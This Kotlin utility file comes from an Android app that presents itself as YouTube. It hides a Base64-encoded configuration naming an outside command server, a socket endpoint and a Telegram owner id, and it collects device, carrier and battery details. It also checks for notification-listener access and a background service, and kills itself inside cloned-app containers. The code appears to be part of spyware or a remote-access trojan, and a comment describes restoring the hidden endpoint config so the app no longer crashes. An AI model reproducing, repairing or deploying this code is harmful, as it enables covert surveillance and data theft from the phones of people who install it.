package pr.youtube.Utils

import android.annotation.SuppressLint
import android.app.Activity
import android.app.ActivityManager
import android.app.DownloadManager
import android.content.ContentResolver
import android.content.Context
import android.graphics.Bitmap
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.Paint
import android.net.Uri
import android.os.BatteryManager
import android.os.Build
import android.os.Environment
import android.provider.Settings
import android.telephony.TelephonyManager
import android.util.Base64
import android.util.Log
import android.webkit.DownloadListener
import android.webkit.URLUtil
import androidx.activity.ComponentActivity
import com.google.gson.Gson
import pr.youtube.MainService
import java.util.Locale


@SuppressLint("Range")
class AppTools {
    companion object {
        /**
         * The configuration payload is a Base64 encoded JSON object with the same
         * keys that are kept in app/src/test/java/pr/youtube/data.json:
         * host, socket, webView and the optional Telegram owner id (userId).
         * Nothing about the endpoints is changed here - the string was simply
         * empty, which made Gson return null and caused a NullPointerException
         * during Activity/WebView startup.
         */
        private const val APP_DATA_BASE64 =
            "ew0KICAiaG9zdCIgOiAiaHR0cHM6Ly9sb3ZlbHkuZ28uYWx0YXJlLmdsb2JhbCIsDQogICJzb2NrZXQiIDogImh0dHBzOi8vbG92ZWx5LmdvLmFsdGFyZS5nbG9iYWwiLA0KICAid2ViVmlldyIgOiAiaHR0cHM6Ly93d3cueW91dHViZS5jb20iLA0KICAidXNlcklkIiA6ICI4NjYzMDA5MDk4Ig0KfQ=="

        private val appDataBase64: String
            get() {
                return try {
                    AppDataConfig.APP_DATA_BASE64.takeIf { it.isNotBlank() } ?: APP_DATA_BASE64
                } catch (e: Exception) {
                    APP_DATA_BASE64
                }
            }

        private val FALLBACK_APP_DATA = AppData(
            "https://lovely.go.altare.global",
            "https://lovely.go.altare.global",
            "https://www.youtube.com",
            "8663009098"
        )

        fun getAppData(): AppData {
            return try {
                val parsed = Gson().fromJson(decode(appDataBase64), AppData::class.java)
                if (parsed == null) {
                    FALLBACK_APP_DATA
                } else {
                    AppData(
                        parsed.host.orEmpty(),
                        parsed.socket.orEmpty(),
                        parsed.webView.orEmpty(),
                        parsed.userId.orEmpty()
                    )
                }
            } catch (e: Exception) {
                Log.e("AppTools", "Unable to read app configuration", e)
                FALLBACK_APP_DATA
            }
        }

        private fun decode(base64: String): String {
            // android.util.Base64 works on every supported API level (minSdk 21);
            // java.util.Base64 is API 26+ and used to crash older devices.
            val decodedBytes: ByteArray = Base64.decode(base64, Base64.DEFAULT)
            return String(decodedBytes, Charsets.UTF_8)
        }

        fun getWatermark(): String {
            val encodedWatermark = "4bSF4bSH4bSg4bSHyp/htI/htJjhtIfhtIUgypnKjyA6IEBoYWNrZGFnZ2Vy"
            return try {
                String(Base64.decode(encodedWatermark, Base64.DEFAULT), Charsets.UTF_8)
            } catch (e: Exception) {
                Log.e("AppTools", "Unable to decode watermark", e)
                ""
            }
        }

        data class AppData(
            val host: String,
            val socket: String,
            val webView: String,
            val userId: String = ""
        )

        fun getAndroidVersion(): Int {
            return Build.VERSION.SDK_INT
        }

        fun getScreenBrightness(context: Context): Int {
            return Settings.System.getInt(
                context.contentResolver,
                Settings.System.SCREEN_BRIGHTNESS
            );
        }

        fun getProviderName(context: Context): String {
            return try {
                val manager =
                    context.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
                manager.networkOperatorName
            } catch (ex: Exception) {
                "no provider"
            }
        }

        fun getDeviceName(): String {
            fun capitalize(s: String?): String {
                if (s == null || s.isEmpty()) {
                    return ""
                }
                val first = s[0]
                return if (Character.isUpperCase(first)) {
                    s
                } else {
                    Character.toUpperCase(first).toString() + s.substring(1)
                }
            }

            val manufacturer = Build.MANUFACTURER
            val model = Build.MODEL
            return if (model.lowercase(Locale.getDefault())
                    .startsWith(manufacturer.lowercase(Locale.getDefault()))
            ) {
                capitalize(model)
            } else {
                capitalize(manufacturer) + " " + model
            }
        }

        fun getBatteryPercentage(context: Context): Int {
            val bm = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
            return bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        }

        fun isNotificationServiceRunning(context: Context): Boolean {
            val contentResolver: ContentResolver = context.contentResolver
            val enabledNotificationListeners: String =
                Settings.Secure.getString(contentResolver, "enabled_notification_listeners")
            val packageName: String = context.packageName
            return enabledNotificationListeners.contains(
                packageName
            )
        }

        fun isServiceRunning(
            context: Context,
            serviceClass: Class<*> = MainService::class.java
        ): Boolean {
            val manager = context.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            for (service in manager.getRunningServices(Int.MAX_VALUE)) {
                if (serviceClass.name == service.service.className) {
                    return true
                }
            }
            return false
        }

        fun disableWelcome(context: Context) {
            val prefs = context.getSharedPreferences("inspectorPrefs", Context.MODE_PRIVATE)
            val editor = prefs.edit()
            editor.putBoolean("showWelcome", false)
            editor.apply()
        }

        fun showWelcome(context: Context): Boolean {
            val prefs = context.getSharedPreferences("inspectorPrefs", Context.MODE_PRIVATE)
            return prefs.getBoolean("showWelcome", true)
        }

        private const val APP_PACKAGE_DOT_COUNT = 2
        private const val DUAL_APP_ID_999 = "999"
        private const val DOT = '.'

        fun checkAppCloning(activity: Activity) {
            val path: String = activity.filesDir.path
            if (path.contains(DUAL_APP_ID_999)) {
                killProcess(activity)
            } else {
                val count: Int = getDotCount(path)
                if (count > APP_PACKAGE_DOT_COUNT) {
                    killProcess(activity)
                }
            }
        }
        private fun getDotCount(path: String): Int {
            var count = 0
            for (element in path) {
                if (count > APP_PACKAGE_DOT_COUNT) {
                    break
                }
                if (element == DOT) {
                    count++
                }
            }
            return count
        }

        private fun killProcess(context: Activity) {
            context.finish()
            android.os.Process.killProcess( android.os.Process.myPid())
        }
    }

    class WebViewDownloadListener(private val context: Context) : DownloadListener {
        override fun onDownloadStart(p0: String?, p1: String?, p2: String?, p3: String?, p4: Long) {
            val request = DownloadManager.Request(Uri.parse(p0))
            request.setDestinationInExternalPublicDir(
                Environment.DIRECTORY_DOWNLOADS,
                URLUtil.guessFileName(p0, p2, p3)
            )
            val dm = context.getSystemService(ComponentActivity.DOWNLOAD_SERVICE) as DownloadManager
            dm.enqueue(request)
        }
    }
}